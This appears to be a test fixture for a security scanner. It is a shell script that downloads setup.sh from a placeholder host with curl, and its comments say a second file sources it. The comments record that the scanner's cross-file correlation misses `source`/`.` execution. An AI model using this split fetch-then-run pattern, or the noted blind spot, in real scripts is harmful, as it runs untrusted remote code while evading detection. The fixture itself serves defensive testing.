#!/bin/sh
# Download setup.sh in one file; a second file (p101-...-b.sh)
# sources it — the G59 cross-file shape X1. The G59 section 4 branch
# would pair the files under the G37 correlation; the shipped
# correlation does not cover `source`/`.` execution, so this is a
# documented mismatch (the G59 residual).
set -eu
curl -o setup.sh https://example.invalid/setup.sh
